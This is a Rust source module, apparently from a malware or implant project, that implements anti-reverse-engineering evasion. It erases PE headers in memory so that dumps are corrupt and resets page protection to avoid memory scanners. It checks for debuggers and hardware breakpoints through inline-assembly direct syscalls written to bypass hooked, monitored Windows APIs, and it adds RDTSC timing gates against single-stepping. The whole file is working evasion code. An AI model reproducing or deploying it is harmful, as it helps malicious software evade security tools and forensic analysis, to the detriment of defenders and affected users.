#![allow(dead_code, unused_imports, unused_variables)]
//! Anti-RE: PE header erasure, HWBP detection, RDTSC timing gates.
//! All sensitive calls route through direct syscalls — zero hooked APIs.

use std::sync::{Arc, Mutex};
use log::{warn, debug};

// ---------------------------------------------------------------------------
// PE header erasure — zeroes MZ/PE sigs so memory dumps are corrupt blobs.
// Uses NtProtectVirtualMemory via direct syscall — never touches kernel32.
// ---------------------------------------------------------------------------

#[cfg(target_os = "windows")]
pub fn erase_pe_headers() -> bool {
    unsafe {
        let peb: *const u8;
        core::arch::asm!("mov {}, gs:[0x60]", out(reg) peb,
            options(nostack, nomem, preserves_flags));
        if peb.is_null() { return false; }

        let image_base = *(peb.add(0x10) as *const *mut u8);
        if image_base.is_null() { return false; }
        if *(image_base as *const u16) != 0x5A4D { return false; }

        let e_lfanew = *(image_base.add(0x3C) as *const u32) as usize;
        if *(image_base.add(e_lfanew) as *const u32) != 0x00004550 { return false; }

        let sz: usize = 4096;

        // Route through direct syscall engine — bypasses hooked VirtualProtect.
        let nt_current_process = -1isize as *mut std::ffi::c_void;
        let protect_result = crate::native::direct_syscall::protect_memory(
            nt_current_process,
            image_base as *mut std::ffi::c_void,
            sz,
            0x04, // PAGE_READWRITE
        );

        if protect_result.is_err() { return false; }

        core::ptr::write_bytes(image_base, 0u8, sz);

        // Restore to PAGE_READONLY. Leaving the first page RW is a
        // red flag for memory scanners.
        let _ = crate::native::direct_syscall::protect_memory(
            nt_current_process,
            image_base as *mut std::ffi::c_void,
            sz,
            0x02, // PAGE_READONLY
        );

        true
    }
}

#[cfg(not(target_os = "windows"))]
pub fn erase_pe_headers() -> bool { false }

// ---------------------------------------------------------------------------
// Hardware breakpoint detection — reads Dr0-Dr3 via direct NtGetContextThread
// syscall. Never touches GetThreadContext in kernel32 (heavily monitored).
// ---------------------------------------------------------------------------

#[cfg(target_os = "windows")]
pub fn detect_hardware_breakpoints() -> bool {
    unsafe {
        // Get SSN for NtGetContextThread from our pre-resolved syscall table.
        let ssn = match crate::native::direct_syscall::get_syscall_number("NtGetContextThread") {
            Some(n) => n,
            None => return false, // Syscall engine not ready — can't check, assume clean.
        };

        // CONTEXT must be 16-byte aligned on x64.
        #[repr(C, align(16))]
        struct AlignedContext {
            // CONTEXT is 1232 bytes on x64. We zero-init a buffer.
            data: [u8; 1232],
        }

        let mut ctx = AlignedContext { data: [0u8; 1232] };

        // ContextFlags is at offset 0x30 in x64 CONTEXT.
        // CONTEXT_DEBUG_REGISTERS = 0x00100010
        let ctx_flags_ptr = ctx.data.as_mut_ptr().add(0x30) as *mut u32;
        *ctx_flags_ptr = 0x00100010;

        // NtGetContextThread(ThreadHandle, PCONTEXT)
        // NtCurrentThread() = -2 as HANDLE
        let thread_handle = -2isize as u64;
        let ctx_ptr = ctx.data.as_mut_ptr() as u64;

        let status: i32;
        core::arch::asm!(
            "mov r10, rcx",  // NtGetContextThread expects r10 = first arg
            "syscall",
            in("rcx") thread_handle,
            in("rdx") ctx_ptr,
            in("eax") ssn,
            out("r10") _,
            out("r11") _,
            lateout("rax") status,
            options(nostack),
        );

        if status < 0 {
            return true; // Can't read context → assume hostile.
        }

        // Dr0 is at offset 0x350, Dr1 at 0x358, Dr2 at 0x360, Dr3 at 0x368
        // on x64 CONTEXT struct.
        let dr0 = *(ctx.data.as_ptr().add(0x350) as *const u64);
        let dr1 = *(ctx.data.as_ptr().add(0x358) as *const u64);
        let dr2 = *(ctx.data.as_ptr().add(0x360) as *const u64);
        let dr3 = *(ctx.data.as_ptr().add(0x368) as *const u64);

        dr0 != 0 || dr1 != 0 || dr2 != 0 || dr3 != 0
    }
}

#[cfg(not(target_os = "windows"))]
pub fn detect_hardware_breakpoints() -> bool { false }

// ---------------------------------------------------------------------------
// RDTSC timing gate — single-stepping burns millions of cycles.
// ---------------------------------------------------------------------------

#[cfg(target_os = "windows")]
pub fn rdtsc_timing_check<F: FnOnce()>(op: F, threshold: u64) -> bool {
    unsafe {
        let t0: u64;
        core::arch::asm!("rdtsc", "shl rdx, 32", "or rax, rdx",
            out("rax") t0, out("rdx") _,
            options(nostack, nomem, preserves_flags));

        op();

        let t1: u64;
        core::arch::asm!("rdtsc", "shl rdx, 32", "or rax, rdx",
            out("rax") t1, out("rdx") _,
            options(nostack, nomem, preserves_flags));

        t1.wrapping_sub(t0) > threshold
    }
}

#[cfg(not(target_os = "windows"))]
pub fn rdtsc_timing_check<F: FnOnce()>(_op: F, _threshold: u64) -> bool { false }

// ---------------------------------------------------------------------------
// Composite debugger check — PEB flags + NtGlobalFlag + HWBP.
// Zero API calls. Pure PEB reads + direct syscall for thread context.
// ---------------------------------------------------------------------------

#[cfg(target_os = "windows")]
pub fn is_debugger_present() -> bool {
    unsafe {
        let peb: *const u8;
        core::arch::asm!("mov {}, gs:[0x60]", out(reg) peb,
            options(nostack, nomem, preserves_flags));
        if peb.is_null() { return false; }

        // PEB.BeingDebugged
        if *peb.add(0x02) != 0 { return true; }

        // NtGlobalFlag — offset 0xBC in x64 PEB (same as WoW64).
        // Heap debug bits: FLG_HEAP_ENABLE_TAIL_CHECK (0x10)
        //                | FLG_HEAP_ENABLE_FREE_CHECK (0x20)
        //                | FLG_HEAP_VALIDATE_PARAMETERS (0x40)
        if *(peb.add(0xBC) as *const u32) & 0x70 != 0 { return true; }

        detect_hardware_breakpoints()
    }
}

#[cfg(not(target_os = "windows"))]
pub fn is_debugger_present() -> bool { false }

// ---------------------------------------------------------------------------
// Coordinator — kept for evasion_controller.rs API compat, nothing more.
// ---------------------------------------------------------------------------

pub struct ObfuscationCoordinator {
    pub headers_erased: bool,
    pub debugger_detected: bool,
}

impl ObfuscationCoordinator {
    pub fn new() -> Self {
        Self { headers_erased: false, debugger_detected: false }
    }

    pub async fn initialize(&mut self) {
        self.headers_erased = erase_pe_headers();
        self.debugger_detected = is_debugger_present();

        if rdtsc_timing_check(|| {
            let mut x = 0u64;
            for i in 0u64..100 { x = x.wrapping_add(i.wrapping_mul(i)); }
            core::hint::black_box(x);
        }, 500_000) {
            self.debugger_detected = true;
        }

        if self.debugger_detected {
            warn!("[anti-re] debugger detected — degraded mode");
        }
    }

    pub fn periodic_check(&mut self) {
        // Re-erase headers only if they haven't been erased yet.
        // Previous version checked for MZ signature (0x5A4D) which was
        // already zeroed by the first erase — making this dead code.
        if !self.headers_erased {
            self.headers_erased = erase_pe_headers();
        }

        if !self.debugger_detected && is_debugger_present() {
            self.debugger_detected = true;
            warn!("[anti-re] debugger attached post-init");
        }
    }

    pub fn cleanup(&mut self) {}

    pub async fn fully_obfuscated_execute<F, T>(&self, func: F) -> T
    where
        F: FnOnce() -> T + Send + 'static,
        T: Send + 'static,
    {
        func()
    }
}

pub async fn initialize_global_obfuscation() -> Arc<Mutex<ObfuscationCoordinator>> {
    let mut c = ObfuscationCoordinator::new();
    c.initialize().await;
    Arc::new(Mutex::new(c))
}
